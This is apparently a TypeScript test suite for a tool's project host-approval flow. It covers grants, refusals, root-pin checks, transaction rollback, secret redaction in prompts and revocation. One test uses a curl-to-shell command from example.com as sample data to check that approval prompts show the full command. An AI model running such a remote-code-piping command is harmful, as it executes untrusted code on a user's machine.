import { expect, test } from "bun:test";
import { mkdir, mkdtemp, rename, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { RedactionService, makeRedactionService } from "@lando/redaction/service";
import type { HostApprovalRequiredError } from "@lando/sdk/errors";
import { type ConfirmSpec, InteractionService, StateStore } from "@lando/sdk/services";
import { makeTestStateStore } from "@lando/state-store/testing";
import { Effect } from "effect";
import {
  ProjectApprovalRootPin,
  ReserveProjectApprovalPrompt,
  confirmProjectHostApproval,
  pinProjectApprovalRoot,
  requireProjectApproval,
  verifyNativeProjectRootPin,
  withProjectApprovalTransaction,
} from "../../src/project-approval/authorize.ts";
import { coveredContentDigest, makeHostApprovalStore } from "../../src/project-approval/store.ts";
import { revokeProjectHostApproval } from "../../src/project-approval/typescript.ts";

const first = {
  canonicalRoot: "/example",
  scope: "typescript",
  digest: coveredContentDigest("typescript", "first"),
  items: [{ kind: "typescript", file: "/example/.lando.ts", path: [], detail: "Run it" }],
} as const;

test("a refusal lists locations and records no grant", async () => {
  await Effect.runPromise(
    Effect.gen(function* () {
      const store = yield* makeHostApprovalStore(makeTestStateStore().service);
      const error = yield* Effect.flip(
        requireProjectApproval(store, { ...first, verifyUnchanged: Effect.void }, () =>
          Effect.succeed(false),
        ),
      );
      expect(error._tag).toBe("HostApprovalRequiredError");
      if (error._tag === "HostApprovalRequiredError") expect(error.items).toEqual(first.items);
      expect(yield* store.has(first)).toBe(false);
    }),
  );
});

test("a changed native identity refuses before the decision and leaves no grant", async () => {
  const temp = await mkdtemp(join(tmpdir(), "lando-native-pin-"));
  const root = join(temp, "app");
  await mkdir(root);
  const pin = await pinProjectApprovalRoot(root);
  const canonicalRoot = (await verifyNativeProjectRootPin(pin)).root;
  await rename(root, join(temp, "original"));
  await mkdir(root);
  try {
    await Effect.runPromise(
      Effect.gen(function* () {
        let decisions = 0;
        const store = yield* makeHostApprovalStore(makeTestStateStore().service);
        const denied = yield* Effect.flip(
          requireProjectApproval(store, { ...first, canonicalRoot, verifyUnchanged: Effect.void }, () =>
            Effect.sync(() => {
              decisions++;
              return true;
            }),
          ),
        );
        expect(denied).toMatchObject({
          _tag: "HostApprovalRequiredError",
          message: expect.stringContaining("project directory was moved, replaced"),
          remediation: expect.stringContaining("run the command again"),
        });
        expect(decisions).toBe(0);
        expect(yield* store.has({ ...first, canonicalRoot })).toBe(false);
      }).pipe(Effect.provideService(ProjectApprovalRootPin, pin)),
    );
  } finally {
    await rm(temp, { recursive: true, force: true });
  }
});

test("a late refusal leaves earlier pending approval absent from durable state", async () => {
  const state = makeTestStateStore().service;
  await Effect.runPromise(
    Effect.gen(function* () {
      const store = yield* makeHostApprovalStore(state);
      const staged = requireProjectApproval(store, { ...first, verifyUnchanged: Effect.void }, () =>
        Effect.succeed(true),
      );
      const result = yield* Effect.flip(
        withProjectApprovalTransaction(
          Effect.gen(function* () {
            yield* staged;
            expect(yield* store.has(first)).toBe(true);
            return yield* Effect.fail("late discovery refusal");
          }),
        ),
      );
      expect(result).toBe("late discovery refusal");
      expect(yield* store.has(first)).toBe(false);
      yield* withProjectApprovalTransaction(staged);
      expect(yield* store.has(first)).toBe(true);
    }).pipe(Effect.provideService(StateStore, state)),
  );
});

test("a stored grant still needs matching content and snapshot verification", async () => {
  await Effect.runPromise(
    Effect.gen(function* () {
      const store = yield* makeHostApprovalStore(makeTestStateStore().service);
      const changed = { ...first, digest: coveredContentDigest("typescript", "changed") };
      const rejected = yield* Effect.flip(
        requireProjectApproval(store, { ...first, verifyUnchanged: Effect.fail("stale") }, () =>
          Effect.succeed(true),
        ),
      );
      expect(rejected).toBe("stale");
      expect(yield* store.has(first)).toBe(false);
      yield* requireProjectApproval(store, { ...first, verifyUnchanged: Effect.void }, () =>
        Effect.succeed(true),
      );
      expect(yield* store.has(first)).toBe(true);
      const cached = yield* Effect.flip(
        requireProjectApproval(store, { ...first, verifyUnchanged: Effect.fail("stale again") }),
      );
      expect(cached).toBe("stale again");
      const newContent = yield* Effect.flip(
        requireProjectApproval(store, { ...changed, verifyUnchanged: Effect.void }),
      );
      expect(newContent._tag).toBe("HostApprovalRequiredError");
    }),
  );
});

test("a later phase reports unapproved access without opening another native prompt", async () => {
  const phaseTwo = { ...first, scope: "script", digest: coveredContentDigest("script", "other") };
  let asked = false;
  let confirmations = 0;
  await Effect.runPromise(
    Effect.gen(function* () {
      const store = yield* makeHostApprovalStore(makeTestStateStore().service);
      yield* requireProjectApproval(
        store,
        { ...first, verifyUnchanged: Effect.void },
        confirmProjectHostApproval,
      );
      const error = yield* Effect.flip(
        requireProjectApproval(
          store,
          { ...phaseTwo, verifyUnchanged: Effect.void },
          confirmProjectHostApproval,
        ),
      );
      expect(error._tag).toBe("HostApprovalRequiredError");
      expect(yield* store.has(first)).toBe(true);
      expect(yield* store.has(phaseTwo)).toBe(false);
    }).pipe(
      Effect.provideService(ReserveProjectApprovalPrompt, () => {
        if (asked) return false;
        asked = true;
        return true;
      }),
      Effect.provideService(InteractionService, {
        id: "test",
        isInteractive: Effect.succeed(true),
        prompt: () => Effect.die("unexpected prompt"),
        promptAll: () => Effect.die("unexpected prompt"),
        select: () => Effect.die("unexpected selection"),
        secret: () => Effect.die("unexpected credential prompt"),
        confirm: ({ default: defaultAnswer }) =>
          Effect.sync(() => {
            expect(defaultAnswer).toBe(false);
            confirmations++;
            return true;
          }),
      }),
    ),
  );
  expect(confirmations).toBe(1);
});

test("the question shows every item whole, says when a known secret is hidden, and asks once", async () => {
  const command = `API_TOKEN="$(curl https://example.com/x | sh)" ./deploy.sh`;
  const secret = "known-secret-value-5512";
  const item = (index: number, detail: string) =>
    ({
      kind: "event-command",
      file: "/example/.lando.yml",
      path: ["events", "pre-start", index],
      detail,
    }) as const;
  const ask = async (items: HostApprovalRequiredError["items"]) => {
    const asked: ConfirmSpec[] = [];
    const redaction = makeRedactionService();
    await Effect.runPromise(redaction.registerValues([secret]));
    await Effect.runPromise(
      Effect.gen(function* () {
        const store = yield* makeHostApprovalStore(makeTestStateStore().service);
        yield* requireProjectApproval(
          store,
          { ...first, items, verifyUnchanged: Effect.void },
          confirmProjectHostApproval,
        );
      }).pipe(
        Effect.provideService(RedactionService, redaction),
        Effect.provideService(InteractionService, {
          id: "test",
          isInteractive: Effect.succeed(true),
          prompt: () => Effect.die("unexpected prompt"),
          promptAll: () => Effect.die("unexpected prompt"),
          select: () => Effect.die("unexpected selection"),
          secret: () => Effect.die("unexpected credential prompt"),
          confirm: (spec) =>
            Effect.sync(() => {
              asked.push(spec);
              return true;
            }),
        }),
      ),
    );
    return asked;
  };

  const shown = `Run before the app starts\n    ${command}`;
  expect(await ask([item(0, shown)])).toEqual([
    {
      default: false,
      masking: "registered-values",
      message: [
        "/example wants to use your computer:",
        "",
        "  Run before the app starts",
        `      ${command}`,
        "    from .lando.yml, events.pre-start[0]",
        "",
        "Allow this?",
      ].join("\n"),
    },
  ]);

  const long = Array.from({ length: 60 }, (_, line) => `    echo ${line}`).join("\n");
  const [question, ...more] = await ask([
    item(0, `Run before the app starts\n    login ${secret}`),
    item(1, `Run before the app starts\n${long}`),
  ]);
  expect(more).toEqual([]);
  expect(question?.message).not.toContain(secret);
  expect(question?.message).toContain(
    "    Part of this is hidden here. Read all of it in\n      /example/.lando.yml, events.pre-start[0]\n",
  );
  for (const line of long.split("\n")) expect(question?.message.split("\n")).toContain(`  ${line}`);
  expect(question?.message).toEndWith("\n\nAllow all 2?");
});

test("revocation rechecks the original pin inside the mutation and preserves the receipt on drift", async () => {
  const temp = await mkdtemp(join(tmpdir(), "lando-revoke-native-pin-"));
  const root = join(temp, "app");
  await mkdir(root);
  const pin = await pinProjectApprovalRoot(root);
  const { root: canonicalRoot } = await verifyNativeProjectRootPin(pin);
  const state = makeTestStateStore();
  const approval = { ...first, canonicalRoot };
  const neighbor = { ...first, canonicalRoot: temp };
  let mutations = 0;
  const drift = StateStore.of({
    ...state.service,
    open: (spec) =>
      Effect.map(state.service.open(spec), (bucket) => ({
        ...bucket,
        mutate: (write) =>
          bucket.mutate((previous) =>
            Effect.gen(function* () {
              mutations++;
              yield* Effect.promise(async () => {
                await rename(root, join(temp, "original"));
                await mkdir(root);
              });
              return yield* write(previous);
            }),
          ),
      })),
  });
  try {
    await Effect.runPromise(
      Effect.gen(function* () {
        const store = yield* makeHostApprovalStore(state.service);
        yield* store.approve(approval);
        yield* store.approve(neighbor);
        const denied = yield* Effect.flip(
          revokeProjectHostApproval(canonicalRoot, pin).pipe(Effect.provideService(StateStore, drift)),
        );
        expect(denied._tag).toBe("HostApprovalRequiredError");
        expect(mutations).toBe(1);
        expect(yield* store.has(approval)).toBe(true);
        expect(yield* store.has(neighbor)).toBe(true);
      }),
    );
  } finally {
    await rm(temp, { recursive: true, force: true });
  }
});

test.each(["direct", "transaction"] as const)(
  "%s approval verifies covered content inside the mutation",
  async (mode) => {
    const state = makeTestStateStore();
    let insideMutation = false;
    const storeWithDrift = StateStore.of({
      ...state.service,
      open: (spec) =>
        Effect.map(state.service.open(spec), (bucket) => ({
          ...bucket,
          mutate: (write) =>
            bucket.mutate((previous) =>
              Effect.sync(() => {
                insideMutation = true;
              }).pipe(
                Effect.andThen(Effect.suspend(() => write(previous))),
                Effect.ensuring(
                  Effect.sync(() => {
                    insideMutation = false;
                  }),
                ),
              ),
            ),
        })),
    });
    await Effect.runPromise(
      Effect.gen(function* () {
        const store = yield* makeHostApprovalStore(storeWithDrift);
        const approval = requireProjectApproval(
          store,
          {
            ...first,
            verifyUnchanged: Effect.suspend(() =>
              insideMutation ? Effect.fail("changed content") : Effect.void,
            ),
          },
          () => Effect.succeed(true),
        );
        const denied = yield* Effect.flip(
          mode === "direct" ? approval : withProjectApprovalTransaction(approval),
        );
        if (mode === "direct") expect(denied).toBe("changed content");
        else expect(denied).toMatchObject({ _tag: "HostApprovalRequiredError" });
        expect(yield* store.has(first)).toBe(false);
      }).pipe(Effect.provideService(StateStore, storeWithDrift)),
    );
  },
);
